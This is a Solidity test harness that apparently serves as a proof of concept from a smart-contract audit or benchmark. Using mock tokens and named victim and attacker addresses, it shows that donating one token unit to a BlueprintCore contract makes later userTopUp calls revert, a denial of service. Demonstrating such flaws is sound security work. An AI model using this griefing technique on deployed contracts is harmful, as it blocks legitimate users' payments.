// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim1 = address(0xB0B1);
        address victim2 = address(0xB0B2);
        address attacker = address(0xA77);

        mockToken.mint(victim1, 1000e18);
        mockToken.mint(victim2, 1000e18);

        vm.prank(victim1);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim2);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.userTopUp.selector, address(mockToken), 100e18
        );

        vm.prank(victim1);
        (bool okBefore, ) = _probe("userTopUp", address(blueprint), data);
        assertTrue(okBefore, "before failed");

        // Attack: dust donation to blueprint
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        // Fresh legitimate top-up from a different victim
        vm.prank(victim2);
        (bool okAfter, ) = _probe("userTopUp", address(blueprint), data);
        assertFalse(okAfter, "after should revert");
    }
}
